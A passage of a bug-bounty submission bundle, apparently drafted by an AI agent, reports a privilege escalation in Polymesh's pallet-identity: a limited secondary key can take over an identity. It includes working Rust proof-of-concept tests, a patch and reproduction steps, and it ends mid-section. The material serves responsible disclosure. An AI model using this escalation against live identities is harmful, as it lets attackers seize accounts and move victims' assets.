# POLYMESH-BH-02 — Submission bundle

This bundle contains the finding, the email draft, the PoC, the reproduction steps, the fresh test evidence, and the supporting notes. Nothing has been sent.

## Contents

1. Finding report
2. Email draft
3. PoC test source
4. PoC patch
5. Reproduction
6. Scope and eligibility
7. Source references
8. Audit dedupe
9. Fresh reproduction evidence
10. Latest release evidence (v8.2.1)

---

# 1. Finding report

# POLYMESH-BH-02 — Secondary key can rotate the primary key and take over the identity

**Status:** PROVEN in the runtime test harness. Not disclosed.
**Target:** Polymesh node, `pallet-identity`
**Source tree:** latest published release `v8.2.1` (commit
`f304ddc9675239deb3c81b5f6f8b98fb9d0260a1`); also reproduced on `develop`
commit `5823de6d7c640934d2a1520144aa414c361a5cc8` (`5823de6`)
**Date:** 2026-11-30
**Severity:** Critical / High (authorization bypass / identity takeover; see §2 and the
scope/eligibility notes)
**CWE:** CWE-269 (Improper Privilege Management), CWE-862 (Missing Authorization)

---

## 1. Summary

A secondary key that holds only the `Identity.add_authorization` extrinsic permission can
issue a `RotatePrimaryKeyToSecondary` authorization for an attacker-controlled account. The
attacker accepts the authorization, becomes the **primary key** of the victim identity, and
the legitimate primary key is demoted to a secondary key with empty permissions.

The same permission also lets the secondary key issue a `JoinIdentity(Permissions::default())`
authorization, adding a new secondary key with **full** permissions.

The pallet already treats key management as primary-key-only:
`add_secondary_keys_with_authorization`, `set_secondary_key_permissions`,
`remove_secondary_keys`, `freeze_secondary_keys` and `unfreeze_secondary_keys` all call
`ensure_primary_key`. The generic `add_authorization` path does not, and it accepts
`JoinIdentity` and `RotatePrimaryKey*` payloads without checking the caller's role or the
granted permissions. A limited secondary key therefore escalates to full control of the
identity.

## 2. Impact

An attacker who controls a secondary key with `Identity.add_authorization` can:

- rotate the primary key to an attacker-controlled account (`RotatePrimaryKeyToSecondary`);
- add a new secondary key with `Permissions::default()` (full access) (`JoinIdentity`);
- then use the new primary/full key to transfer assets, move portfolio funds, change
  permissions, remove the legitimate keys, and act as the identity everywhere the identity
  has authority.

The legitimate primary key is demoted to a secondary key with the permissions chosen by the
attacker (empty in the PoC). The takeover is persistent until governance intervention.

The attacker does **not** need asset, portfolio, settlement, or any other permission. The
only permission required is `Identity.add_authorization`, which is a plausible delegation for
a key-management or onboarding role. `Permissions::default()` is permissive (full access) and
includes `Identity.add_authorization`, so a secondary key added with the default permissions
also has the takeover path, even though `set_secondary_key_permissions` is primary-only.

## 3. Affected code

| File | Lines | Role |
|---|---|---|
| `pallets/identity/src/lib.rs` | 698-710 | `add_authorization` extrinsic; calls `base_add_authorization` |
| `pallets/identity/src/auth.rs` | 30-49 | `base_add_authorization`: `ensure_perms(origin)` then only length-checks `JoinIdentity`/`RotatePrimaryKeyToSecondary` |
| `pallets/identity/src/auth.rs` | 52-91 | `add_auth`: stores `authorized_by: from` (the DID, not the primary key) |
| `pallets/identity/src/keys.rs` | 364-379 | `base_rotate_primary_key_to_secondary`: accepts the auth and calls `common_rotate_primary_key` |
| `pallets/identity/src/keys.rs` | 296-330 | `common_rotate_primary_key`: replaces the primary key and optionally demotes the old primary |

Line numbers are from `v8.2.1`. The same functions are present at the `develop` commit
`5823de6` with the same logic.

The vulnerable check is the absence of a check. `base_add_authorization` does:

```rust
let from_did = Self::ensure_perms(origin)?;
if let AuthorizationData::JoinIdentity(perms)
| AuthorizationData::RotatePrimaryKeyToSecondary(perms) = &authorization_data
{
    Self::ensure_perms_length_limited(perms)?;
}
Ok(Self::add_auth(from_did, target, authorization_data, expiry)?)
```

`ensure_perms` only proves that the caller may call `Identity.add_authorization`. It does not
prove that the caller is the primary key, and it does not compare the permissions in the
authorization with the caller's own permissions. `add_auth` records `authorized_by` as the
DID, so the later acceptance path cannot tell whether the authorization came from the primary
key or from a secondary key.

## 4. Why this is a vulnerability, not the documented behavior

The internal specification says `add_authorization` is callable by "any permissioned key of
issuer DID" (`docs/spec/01-identity-keys.md`, extrinsic table). That is the documented
capability. The same specification also states the invariant:

> "When adding a new 'identity administration' extrinsic, decide explicitly whether secondary
> keys may call it; default to primary-only for anything that changes the key set or
> permissions (a secondary key must never be able to escalate its own permissions)."
> — `docs/spec/02-permissions.md`, §6

and the review checklist:

> "No path grants a secondary key the ability to modify its own or others' permissions."
> — `docs/spec/02-permissions.md`, §9

`RotatePrimaryKey*` and `JoinIdentity` are exactly the operations that change the key set and
grant permissions. The code enforces the primary-only boundary on the direct key-management
extrinsics but not on the authorization path. A secondary key with `add_authorization` can
therefore do what `set_secondary_key_permissions` explicitly forbids it to do. The existing
test `only_primary_key_can_add_secondary_key_permissions` confirms the intended boundary for
the direct path; BH-02 is the bypass through the two-phase authorization path.

The primary key granted `add_authorization`, but that permission is not documented as
"equivalent to primary-key control". A key manager trusted to invite new keys is not
expected to be able to replace the primary key. The escalation is the vulnerability.

## 5. Attack scenario

1. Alice is an identity with primary key `A`. Alice adds Bob's key `B` as a secondary key
   with a restricted permission set that contains only `Identity.add_authorization`
   (for example, a key-manager/onboarding role).
2. Bob creates an authorization:
   `add_authorization(target = C, data = RotatePrimaryKeyToSecondary(Permissions::empty()))`.
   The permission check passes because Bob has `Identity.add_authorization`.
3. Charlie (the attacker, key `C`) calls `rotate_primary_key_to_secondary(auth_id)`.
4. `common_rotate_primary_key` sets `C` as the primary key of Alice's identity and demotes
   `A` to a secondary key with empty permissions.
5. Charlie now controls the identity. Alice's original key can no longer perform
   primary-only actions.

A second variant uses `JoinIdentity(Permissions::default())` to add `C` as a full-permission
secondary key without rotating the primary key. Both variants are covered by the PoC.

## 6. Proof of concept

The PoC is a pair of tests appended to `pallets/runtime/tests/src/identity_test.rs`. The full
test code is in `SUBMISSION/04_poc_test.rs`; the patch is `SUBMISSION/03_poc_tests.patch`.

Key points of the test setup:

- `add_secondary_key_with_perms(alice.did, bob.acc(), bob_perms)` gives Bob only
  `Identity.add_authorization`.
- `pallet_permissions::with_call_metadata::<TestStorage, _>(call.get_call_metadata(), ...)`
  simulates the real extrinsic metadata (`Identity.add_authorization`), so the permission
  check is the same one a live transaction uses.
- The rotation test then calls `Identity::rotate_primary_key_to_secondary(charlie.origin(),
  auth_id)` and asserts `Identity::get_primary_key(alice.did) == charlie.acc()`.
- The join test asserts Charlie's permissions are `Permissions::default()`.

Observed result (both tests pass):

```
running 11 tests
test identity_test::secondary_key_can_rotate_primary_key ... ok
test identity_test::secondary_key_can_grant_full_permissions ... ok
test identity_test::only_primary_key_can_add_secondary_key_permissions ... ok
...
test result: ok. 11 passed; 0 failed; 0 ignored; 0 measured; 686 filtered out
```

The existing `only_primary_key_can_add_secondary_key_permissions` test passes in the same run,
which shows the direct path is protected and the authorization path is the bypass.

Fresh reproduction (2026-11-30): the same patch was applied to a fresh clone of
`PolymeshAssociation/Polymesh` at commit `5823de6d7c640934d2a1520144aa414c361a5cc8`, and the
test crate was rebuilt cold in Docker (`rust:latest`, pinned `nightly-2026-09-01`, 4 vCPU).
The cold build finished in 8m 22s and all 11 tests passed (686 filtered out). Full log:
`evidence/bh02_fresh_repro.log`.

The same patch was then run against the latest published release, `v8.2.1` (commit
`f304ddc9675239deb3c81b5f6f8b98fb9d0260a1`): 11 passed, 0 failed, 686 filtered out. The
rebuild was incremental (1m 34s) because the target cache was reused; the v8.2.1 source has
the same `base_add_authorization`, `base_rotate_primary_key_to_secondary` and
`common_rotate_primary_key`. Full log: `evidence/bh02_v821_repro.log`.

## 7. Reproduction

From the `polymesh-node` checkout:

```bash
export CARGO_HOME=/workspace/build/cargo
export RUSTUP_HOME=/workspace/build/rustup
export PATH=/workspace/build/cargo/bin:$PATH

# Apply the PoC patch (or append SUBMISSION/04_poc_test.rs to
# pallets/runtime/tests/src/identity_test.rs).
git apply SUBMISSION/03_poc_tests.patch

SKIP_WASM_BUILD=1 cargo test -p polymesh-runtime-tests --locked --lib -- \
  secondary_key_ --nocapture
```

Expected: the two `secondary_key_can_*` tests pass. The build takes about 8-13 seconds
incremental on the prepared workspace; a cold build of the runtime test crate takes longer.

The tests do not require a live network, a node, or any credentials.

## 8. Root cause

`base_add_authorization` conflates two different authorities:

- the authority to call `Identity.add_authorization`, which a secondary key may hold; and
- the authority to change the identity's primary key or grant permissions, which the pallet
  reserves to the primary key.

The authorization payload is stored with `authorized_by: from` (the DID), losing the
distinction between a primary-key issuer and a secondary-key issuer. The acceptance path
(`accept_auth_with`) validates the authorization's existence and expiry but not the issuer's
role. There is no `ensure_primary_key` check for `JoinIdentity`, `RotatePrimaryKey`, or
`RotatePrimaryKeyToSecondary`, and no subset check between the caller's permissions and the
permissions being granted.

## 9. Remediation

At least one of the following, preferably the first:

1. **Primary-only key-management authorizations.** In `base_add_authorization`, require the
   caller to be the primary key when `authorization_data` is `JoinIdentity`,
   `RotatePrimaryKey`, or `RotatePrimaryKeyToSecondary`. Use `ensure_primary_key(origin)`
   instead of `ensure_perms(origin)` for those payloads. This matches the existing
   primary-only checks on `add_secondary_keys_with_authorization`,
   `set_secondary_key_permissions`, `remove_secondary_keys`, and the freeze/unfreeze calls.
2. **Permission-subset enforcement.** If secondary keys must be allowed to issue these
   authorizations, require the granted `Permissions` to be a subset of the caller's
   permissions, and forbid a secondary key from granting `Permissions::default()` or any
   permission it does not itself hold. This is a weaker fix because it still lets a
   sufficiently privileged secondary key rotate the primary key.
3. **Record the issuer key.** Store the issuing key (not only the DID) in the authorization
   and require it to be the primary key at acceptance time. This is useful defense in depth
   even with fix 1.

Add regression tests for both the rotation and join variants, including a negative test that a
secondary key without `Identity.add_authorization` cannot issue them.

## 10. Limitations and honesty

- The exploit requires the victim's primary key to grant the attacker's secondary key the
  `Identity.add_authorization` permission. If that permission is never granted, the path is
  not reachable. The report does not claim this is a default configuration.
- The PoC runs in the runtime test harness (`polymesh-runtime-tests`), not on a live
  mainnet/testnet node. It exercises the same pallet code and the same permission check a
  live extrinsic uses.
- The test uses the repository's `add_secondary_key_with_perms` helper, which calls
  `Identity::add_auth` directly for setup. The exploit itself calls the real
  `Identity::add_authorization` entry point with the real call metadata.
- No mainnet state, funds, or users were touched. No transaction was submitted.
- The finding has not been reviewed by an independent model or a second human. The
  independent-review step is still open.
- The audit reports in `audit/` were searched for duplicates: the Hashlock v8.0.0 report's
  finding list (H-01…L-11) does not include this issue; the v6 SRLabs report's
  `add_authorization` item is a weight/DoS issue, not a permission escalation; the v7 Hacken
  report covers contracts/staking and does not list it. This is not a guarantee of novelty.

## 11. Evidence

| Artifact | Path |
|---|---|
| This report | `findings/POLYMESH-BH-02/FINDING_BH-02.md` |
| PoC test source | `findings/POLYMESH-BH-02/SUBMISSION/04_poc_test.rs` |
| PoC patch | `findings/POLYMESH-BH-02/SUBMISSION/03_poc_tests.patch` |
| Test log | `findings/POLYMESH-BH-02/evidence/bh02_test.log` |
| Reproduction notes | `findings/POLYMESH-BH-02/SUBMISSION/05_REPRODUCTION.md` |
| Source references | `findings/POLYMESH-BH-02/SUBMISSION/07_SOURCE_REFERENCES.md` |
| Scope/eligibility notes | `findings/POLYMESH-BH-02/SUBMISSION/06_SCOPE_AND_ELIGIBILITY.md` |
| Audit dedupe notes | `findings/POLYMESH-BH-02/SUBMISSION/08_AUDIT_DEDUPE.md` |
| Email draft | `findings/POLYMESH-BH-02/SUBMISSION/01_EMAIL.txt` |

## 12. Disclosure status

Not disclosed. No email, issue, pull request, or bounty submission has been sent. The
operator decides whether and when to submit. The Polymesh self-hosted program's published
channel is `bugbounty@polymesh.network`; the email draft is prepared but unsent.

---

# 2. Email draft

To: bugbounty@polymesh.network
Subject: Polymesh identity authorization privilege escalation — secondary key can rotate the primary key

This report was prepared by an AI agent (OpenHands) on behalf of the account owner. The
operator is responsible for reviewing it before sending; the technical claims and the PoC are
the operator's responsibility.

Hello Polymesh security team,

I am reporting a privilege escalation in pallet-identity. A secondary key that holds only the
Identity.add_authorization permission can issue a RotatePrimaryKeyToSecondary authorization
for an attacker-controlled account. The attacker accepts it, becomes the primary key of the
victim identity, and the legitimate primary key is demoted to a secondary key with empty
permissions. The same permission also allows a JoinIdentity(Permissions::default())
authorization, which adds a full-permission secondary key without rotating the primary key.

Affected code (Polymesh node, latest published release v8.2.1, commit
f304ddc9675239deb3c81b5f6f8b98fb9d0260a1; also present on develop commit
5823de6d7c640934d2a1520144aa414c361a5cc8):

- pallets/identity/src/lib.rs:698-710 — add_authorization extrinsic
- pallets/identity/src/auth.rs:30-49 — base_add_authorization: ensure_perms(origin) only
- pallets/identity/src/auth.rs:69-78 — authorized_by is stored as the DID, not the key
- pallets/identity/src/keys.rs:364-379 — rotate_primary_key_to_secondary acceptance
- pallets/identity/src/keys.rs:296-330 — common_rotate_primary_key

Why it is a vulnerability:

base_add_authorization checks only that the caller may call Identity.add_authorization. It
does not require the caller to be the primary key, and it does not compare the permissions in
the authorization with the caller's permissions. The pallet already reserves the direct
key-management extrinsics (add_secondary_keys_with_authorization,
set_secondary_key_permissions, remove_secondary_keys, freeze/unfreeze) to the primary key.
The two-phase authorization path is the equivalent of those operations and does not enforce
the same boundary. The repository's own specification says "a secondary key must never be
able to escalate its own permissions" (docs/spec/02-permissions.md §6), and the review
checklist says "No path grants a secondary key the ability to modify its own or others'
permissions" (§9).

Impact:

An attacker with a secondary key holding Identity.add_authorization can take over the
identity: rotate the primary key to an attacker key, add a full-permission key, then transfer
assets, move portfolio funds, change permissions, and remove the legitimate keys. The
attacker needs no asset, portfolio, or settlement permission. The only prerequisite is that
the victim's primary key granted the secondary key Identity.add_authorization (for example,
for a key-manager or onboarding role). Permissions::default() is permissive and includes that
permission, so a default-permission secondary key has the same path. The takeover is
persistent until governance intervention. I would assess this as High, or Critical if a
secondary key with only add_authorization is treated as having no rights to the identity;
the final classification is yours.

Proof of concept:

Two tests are appended to pallets/runtime/tests/src/identity_test.rs. They run in the
repository's polymesh-runtime-tests harness and exercise the real add_authorization entry
point with the real call metadata:

    SKIP_WASM_BUILD=1 cargo test -p polymesh-runtime-tests --locked --lib -- \
      secondary_key_ --nocapture

Observed:

    test identity_test::secondary_key_can_rotate_primary_key ... ok
    test identity_test::secondary_key_can_grant_full_permissions ... ok
    test identity_test::only_primary_key_can_add_secondary_key_permissions ... ok
    test result: ok. 11 passed; 0 failed; ...

The third test is pre-existing and shows the direct key-management path is primary-only; the
first two show the authorization path bypasses it. I reproduced this on a fresh clone of the
public repository at that commit, not only on a prebuilt workspace: a cold rebuild of the
runtime test crate finished in 8m22s and the same 11 tests passed. I also applied the same
patch to the latest published release, v8.2.1 (commit f304ddc): 11 passed, 0 failed, 686
filtered out.

Suggested remediation:

1. Require the primary key for JoinIdentity, RotatePrimaryKey, and
   RotatePrimaryKeyToSecondary authorizations (use ensure_primary_key instead of
   ensure_perms for those payloads), or
2. enforce that the granted Permissions are a subset of the caller's permissions, and
   forbid a secondary key from granting Permissions::default() or any permission it does not
   itself hold, and
3. record the issuing key in the authorization and re-check it at acceptance time.

I have not tested on mainnet or testnet, have not submitted any transaction, and have not
touched any real funds or users. The PoC is a unit test in the repository's test harness.
The issue was checked against the audit reports shipped in audit/ (Hashlock v8.0.0, SRLabs
v6, Hacken v7); I did not find a matching report, but I cannot guarantee it is not a
duplicate.

Attachments:

- BH-02_SUBMISSION.pdf — all of the below in one PDF
- 02_TECHNICAL_REPORT.md — full technical report
- 03_poc_tests.patch — test patch
- 04_poc_test.rs — test source
- 05_REPRODUCTION.md — reproduction steps
- 06_SCOPE_AND_ELIGIBILITY.md — scope and eligibility notes
- 07_SOURCE_REFERENCES.md — source excerpts and line references
- 08_AUDIT_DEDUPE.md — audit search notes

Please let me know if you need a different format or additional evidence.

Regards,
[operator name]

---

# 3. PoC test source

// POLYMESH-BH-02 proof of concept.
//
// Append these two tests to `pallets/runtime/tests/src/identity_test.rs` in a
// `polymesh-node` checkout at `5823de6d7c640934d2a1520144aa414c361a5cc8`, then run:
//
//   SKIP_WASM_BUILD=1 cargo test -p polymesh-runtime-tests --locked --lib -- \
//     secondary_key_ --nocapture
//
// The tests rely on the imports already present at the top of identity_test.rs.

// PoC: a secondary key holding only `identity.add_authorization` can mint a new
// key with full permissions, bypassing the primary-key-only key-management path.
#[test]
fn secondary_key_can_grant_full_permissions() {
    ExtBuilder::default()
        .monied(true)
        .build()
        .execute_with(|| {
            use frame_support::traits::GetCallMetadata;

            let alice = User::new(Sr25519Keyring::Alice);
            let bob = User::new_with(alice.did, Sr25519Keyring::Bob);
            let charlie = User::new_with(alice.did, Sr25519Keyring::Charlie);

            // Bob is a limited secondary key: only `identity.add_authorization`.
            let bob_perms = Permissions::from_pallet_permissions(vec![PalletPermissions::new(
                PalletName::from("Identity"),
                SubsetRestriction::These(
                    [ExtrinsicName::from("add_authorization")]
                        .into_iter()
                        .collect(),
                ),
            )]);
            add_secondary_key_with_perms(alice.did, bob.acc(), bob_perms);

            // Bob creates a JoinIdentity authorization for Charlie with full permissions.
            let call = RuntimeCall::Identity(pallet_identity::Call::add_authorization {
                target: Signatory::Account(charlie.acc()),
                data: AuthorizationData::JoinIdentity(Permissions::default()),
                expiry: None,
            });
            pallet_permissions::with_call_metadata::<TestStorage, _>(
                call.get_call_metadata(),
                || {
                    Identity::add_authorization(
                        bob.origin(),
                        Signatory::Account(charlie.acc()),
                        AuthorizationData::JoinIdentity(Permissions::default()),
                        None,
                    )
                },
            )
            .expect("Bob should be able to add the authorization");

            let auth_id = get_last_auth_id(&Signatory::Account(charlie.acc()));
            assert_ok!(Identity::join_identity_as_key(charlie.origin(), auth_id));

            let charlie_sk = get_secondary_keys(alice.did)
                .into_iter()
                .find(|sk| sk.key == charlie.acc())
                .expect("Charlie joined Alice's identity");
            assert_eq!(charlie_sk.permissions, Permissions::default());
        });
}

// PoC: a secondary key holding only `identity.add_authorization` can rotate the
// identity's primary key to an accomplice, taking over the identity.
#[test]
fn secondary_key_can_rotate_primary_key() {
    ExtBuilder::default()
        .monied(true)
        .build()
        .execute_with(|| {
            use frame_support::traits::GetCallMetadata;

            let alice = User::new(Sr25519Keyring::Alice);
            let bob = User::new_with(alice.did, Sr25519Keyring::Bob);
            let charlie = User::new_with(alice.did, Sr25519Keyring::Charlie);

            let bob_perms = Permissions::from_pallet_permissions(vec![PalletPermissions::new(
                PalletName::from("Identity"),
                SubsetRestriction::These(
                    [ExtrinsicName::from("add_authorization")]
                        .into_iter()
                        .collect(),
                ),
            )]);
            add_secondary_key_with_perms(alice.did, bob.acc(), bob_perms);

            let call = RuntimeCall::Identity(pallet_identity::Call::add_authorization {
                target: Signatory::Account(charlie.acc()),
                data: AuthorizationData::RotatePrimaryKeyToSecondary(Permissions::empty()),
                expiry: None,
            });
            pallet_permissions::with_call_metadata::<TestStorage, _>(
                call.get_call_metadata(),
                || {
                    Identity::add_authorization(
                        bob.origin(),
                        Signatory::Account(charlie.acc()),
                        AuthorizationData::RotatePrimaryKeyToSecondary(Permissions::empty()),
                        None,
                    )
                },
            )
            .expect("Bob should be able to add the rotation authorization");

            let auth_id = get_last_auth_id(&Signatory::Account(charlie.acc()));
            assert_ok!(Identity::rotate_primary_key_to_secondary(
                charlie.origin(),
                auth_id
            ));

            assert_eq!(
                Identity::get_primary_key(alice.did).unwrap(),
                charlie.acc(),
                "Charlie became the primary key of Alice's identity"
            );
        });
}

---

# 4. PoC patch

```diff
diff --git a/pallets/runtime/tests/src/identity_test.rs b/pallets/runtime/tests/src/identity_test.rs
index 31844fd..6c94f8a 100644
--- a/pallets/runtime/tests/src/identity_test.rs
+++ b/pallets/runtime/tests/src/identity_test.rs
@@ -1981,3 +1981,114 @@ fn cdd_register_did_events() {
             );
         });
 }
+
+// PoC: a secondary key holding only `identity.add_authorization` can mint a new
+// key with full permissions, bypassing the primary-key-only key-management path.
+#[test]
+fn secondary_key_can_grant_full_permissions() {
+    ExtBuilder::default()
+        .monied(true)
+        .build()
+        .execute_with(|| {
+            use frame_support::traits::GetCallMetadata;
+
+            let alice = User::new(Sr25519Keyring::Alice);
+            let bob = User::new_with(alice.did, Sr25519Keyring::Bob);
+            let charlie = User::new_with(alice.did, Sr25519Keyring::Charlie);
+
+            // Bob is a limited secondary key: only `identity.add_authorization`.
+            let bob_perms = Permissions::from_pallet_permissions(vec![PalletPermissions::new(
+                PalletName::from("Identity"),
+                SubsetRestriction::These(
+                    [ExtrinsicName::from("add_authorization")]
+                        .into_iter()
+                        .collect(),
+                ),
+            )]);
+            add_secondary_key_with_perms(alice.did, bob.acc(), bob_perms);
+
+            // Bob creates a JoinIdentity authorization for Charlie with full permissions.
+            let call = RuntimeCall::Identity(pallet_identity::Call::add_authorization {
+                target: Signatory::Account(charlie.acc()),
+                data: AuthorizationData::JoinIdentity(Permissions::default()),
+                expiry: None,
+            });
+            pallet_permissions::with_call_metadata::<TestStorage, _>(
+                call.get_call_metadata(),
+                || {
+                    Identity::add_authorization(
+                        bob.origin(),
+                        Signatory::Account(charlie.acc()),
+                        AuthorizationData::JoinIdentity(Permissions::default()),
+                        None,
+                    )
+                },
+            )
+            .expect("Bob should be able to add the authorization");
+
+            let auth_id = get_last_auth_id(&Signatory::Account(charlie.acc()));
+            assert_ok!(Identity::join_identity_as_key(charlie.origin(), auth_id));
+
+            let charlie_sk = get_secondary_keys(alice.did)
+                .into_iter()
+                .find(|sk| sk.key == charlie.acc())
+                .expect("Charlie joined Alice's identity");
+            assert_eq!(charlie_sk.permissions, Permissions::default());
+        });
+}
+
+// PoC: a secondary key holding only `identity.add_authorization` can rotate the
+// identity's primary key to an accomplice, taking over the identity.
+#[test]
+fn secondary_key_can_rotate_primary_key() {
+    ExtBuilder::default()
+        .monied(true)
+        .build()
+        .execute_with(|| {
+            use frame_support::traits::GetCallMetadata;
+
+            let alice = User::new(Sr25519Keyring::Alice);
+            let bob = User::new_with(alice.did, Sr25519Keyring::Bob);
+            let charlie = User::new_with(alice.did, Sr25519Keyring::Charlie);
+
+            let bob_perms = Permissions::from_pallet_permissions(vec![PalletPermissions::new(
+                PalletName::from("Identity"),
+                SubsetRestriction::These(
+                    [ExtrinsicName::from("add_authorization")]
+                        .into_iter()
+                        .collect(),
+                ),
+            )]);
+            add_secondary_key_with_perms(alice.did, bob.acc(), bob_perms);
+
+            let call = RuntimeCall::Identity(pallet_identity::Call::add_authorization {
+                target: Signatory::Account(charlie.acc()),
+                data: AuthorizationData::RotatePrimaryKeyToSecondary(Permissions::empty()),
+                expiry: None,
+            });
+            pallet_permissions::with_call_metadata::<TestStorage, _>(
+                call.get_call_metadata(),
+                || {
+                    Identity::add_authorization(
+                        bob.origin(),
+                        Signatory::Account(charlie.acc()),
+                        AuthorizationData::RotatePrimaryKeyToSecondary(Permissions::empty()),
+                        None,
+                    )
+                },
+            )
+            .expect("Bob should be able to add the rotation authorization");
+
+            let auth_id = get_last_auth_id(&Signatory::Account(charlie.acc()));
+            assert_ok!(Identity::rotate_primary_key_to_secondary(
+                charlie.origin(),
+                auth_id
+            ));
+
+            assert_eq!(
+                Identity::get_primary_key(alice.did).unwrap(),
+                charlie.acc(),
+                "Charlie became the primary key of Alice's identity"
+            );
+        });
+}
```

---

# 5. Reproduction

# POLYMESH-BH-02 — Reproduction

## Environment

- `polymesh-node` at commit `5823de6d7c640934d2a1520144aa414c361a5cc8` (`5823de6`,
  `develop`).
- Rust toolchain used by the project (the prepared workspace used
  `/workspace/build/cargo/bin/cargo` with `RUSTUP_HOME=/workspace/build/rustup`).
- No network, node, or credentials are required. The test runs in the repository's
  `polymesh-runtime-tests` harness.

## Steps

1. From the repository root, apply the PoC patch:

   ```bash
   git apply SUBMISSION/03_poc_tests.patch
   ```

   If the patch does not apply because the file has moved, append
   `SUBMISSION/04_poc_test.rs` to `pallets/runtime/tests/src/identity_test.rs`
   instead.

2. Run the two tests:

   ```bash
   export CARGO_HOME=/workspace/build/cargo
   export RUSTUP_HOME=/workspace/build/rustup
   export PATH=/workspace/build/cargo/bin:$PATH

   SKIP_WASM_BUILD=1 cargo test -p polymesh-runtime-tests --locked --lib -- \
     secondary_key_ --nocapture
   ```

3. Expected result:

   ```
   running 11 tests
   test identity_test::secondary_key_can_rotate_primary_key ... ok
   test identity_test::secondary_key_can_grant_full_permissions ... ok
   test identity_test::only_primary_key_can_add_secondary_key_permissions ... ok
   ...
   test result: ok. 11 passed; 0 failed; ...
   ```

   The first two tests are the PoC. The third is the pre-existing test that shows
   the direct key-management path is primary-only.

## What the tests do

### `secondary_key_can_grant_full_permissions`

1. Creates Alice's identity and adds Bob as a secondary key with only
   `Identity.add_authorization`.
2. Bob calls the real `Identity.add_authorization` entry point with
   `JoinIdentity(Permissions::default())` targeting Charlie. The call is wrapped
   in `with_call_metadata` so the permission check sees the real
   `Identity.add_authorization` call metadata.
3. Charlie accepts with `join_identity_as_key`.
4. The test asserts Charlie's permissions are `Permissions::default()` (full).

### `secondary_key_can_rotate_primary_key`

1. Same setup: Bob has only `Identity.add_authorization`.
2. Bob creates `RotatePrimaryKeyToSecondary(Permissions::empty())` for Charlie.
3. Charlie accepts with `rotate_primary_key_to_secondary`.
4. The test asserts `Identity::get_primary_key(alice.did) == charlie.acc()`.

## Cleanup

```bash
git apply -R SUBMISSION/03_poc_tests.patch
```

or remove the appended tests from `pallets/runtime/tests/src/identity_test.rs`.

## Fresh clean-clone reproduction (2026-11-30)

The PoC was re-run on a fresh clone of the public repository, not only on the workspace where
it was written:

```bash
git init polymesh-node
cd polymesh-node
git remote add origin https://github.com/PolymeshAssociation/Polymesh.git
git fetch --depth=1 origin 5823de6d7c640934d2a1520144aa414c361a5cc8
git checkout FETCH_HEAD
git apply /path/to/03_poc_tests.patch

docker run --rm \
  -v "$PWD":/work \
  -v /path/to/POLYMESH-BH-02:/bh02:ro \
  -v /path/to/target:/target \
  -w /work rust:latest bash -lc '
    apt-get update && apt-get install -y --no-install-recommends \
      clang libclang-dev protobuf-compiler cmake pkg-config libssl-dev git
    export SKIP_WASM_BUILD=1 CARGO_TARGET_DIR=/target
    cargo test -p polymesh-runtime-tests --locked --lib -- secondary_key_ --nocapture
  '
```

Result: cold build `Finished ... in 8m 22s`, `11 passed; 0 failed; 686 filtered out`.
Full log: `evidence/bh02_fresh_repro.log`.

### Latest published release: v8.2.1

```bash
git worktree add --detach /workspace/polymesh-v821 v8.2.1
cd /workspace/polymesh-v821
git apply /path/to/03_poc_tests.patch

SKIP_WASM_BUILD=1 CARGO_TARGET_DIR=/target \
  cargo test -p polymesh-runtime-tests --locked --lib -- \
  secondary_key_ --nocapture
```

Result: `11 passed; 0 failed; 686 filtered out`. The rebuild was incremental (1m 34s) because
the target cache was reused; `v8.2.1` has the same `base_add_authorization`,
`base_rotate_primary_key_to_secondary` and `common_rotate_primary_key`. Full log:
`evidence/bh02_v821_repro.log`.

## Notes

- The PoC uses the repository's `add_secondary_key_with_perms` helper for setup.
  That helper calls `Identity::add_auth` directly; it is only used to place Bob in
  the restricted permission state. The exploit itself goes through the real
  `Identity::add_authorization` extrinsic entry point.
- The test runtime is the same runtime used by the repository's integration
  tests. It is not a mock of the identity pallet.
- The exploit does not require a live chain. It is a logic flaw in the pallet.

---

# 6. Scope and eligibility

# POLYMESH-BH-02 — Scope and eligibility notes

## Program

- **Program:** Polymesh Bug Bounty.
- **Official policy:** `https://polymesh.network/bug-bounty` (retrieved 2026-11-30).
- **Terms and Conditions:** `https://polymesh.network/bug-bounty/rules/` (retrieved
  2026-11-30).
- **Submission channel:** `bugbounty@polymesh.network`, with the report in the body of the
  email.
- **Maximum reward:** USD 40,000 for an exceptional critical impact demonstrated end to end
  against Mainnet code. There is no set amount, range, or minimum for any severity.
- **Discretion:** all eligibility, severity, and reward decisions are at Polymesh's sole and
  final discretion.

## In-scope asset

- Polymesh node / runtime, `pallet-identity`.
- The latest published release is `v8.2.1` (commit
  `f304ddc9675239deb3c81b5f6f8b98fb9d0260a1`). The vulnerable functions are present there,
  and the PoC passes on `v8.2.1`: 11 passed, 0 failed, 686 filtered out.
- The same code is present on the `develop` commit
  `5823de6d7c640934d2a1520144aa414c361a5cc8`, where the cold clean-clone build was run.
- The PoC runs in the repository's runtime test harness, which exercises the same pallet code
  and the same permission check as a live extrinsic.

## Why it is a security vulnerability

- It is an **authorization bypass**: a secondary key with one limited permission can perform
  a primary-key-only key-management operation.
- It is a **privilege escalation**: the attacker moves from a restricted secondary key to the
  identity's primary key (or to a full-permission secondary key).
- It is **persistent**: the attacker becomes the primary key; the legitimate primary key is
  demoted and cannot undo the change without the attacker's cooperation or governance.
- It affects **all assets and portfolios** controlled by the identity, not just one asset.
- It violates the project's own documented invariant:
  "a secondary key must never be able to escalate its own permissions"
  (`docs/spec/02-permissions.md` §6).

## Prerequisite and severity discussion

The attacker must control a secondary key to which the victim's primary key has granted the
`Identity.add_authorization` permission. This is not a default permission. The report should
state this plainly; it is the main reason a reviewer might argue the issue is "working as
documented" or "requires a privileged role".

The counter-argument, which the report makes:

- `Identity.add_authorization` is a narrow, plausible delegation for onboarding/key-management
  roles. It is not documented as equivalent to primary-key control.
- The pallet reserves the direct key-management extrinsics
  (`add_secondary_keys_with_authorization`, `set_secondary_key_permissions`,
  `remove_secondary_keys`, freeze/unfreeze) to the primary key. The authorization path is the
  two-phase equivalent of those operations and should enforce the same boundary.
- The project's own invariant says no path may let a secondary key escalate its permissions.
  The code enforces this for the direct path but not for `JoinIdentity`/`RotatePrimaryKey*`.
- A key manager who can invite a new key with limited permissions is not expected to be able
  to replace the primary key. The escalation is the vulnerability, not the delegation itself.

Severity recommendation: **Critical** if the program accepts privilege escalation from a
limited permission; **High** if the program treats the `add_authorization` permission as a
highly privileged role. Do not claim a specific payout.

## Payability analysis under the official rules

### Is it in scope?

Yes. The affected code is `pallet-identity` in the Polymesh node Rust source, deployed in the
Mainnet runtime. The policy's in-scope list includes "the Polymesh node Rust source code and
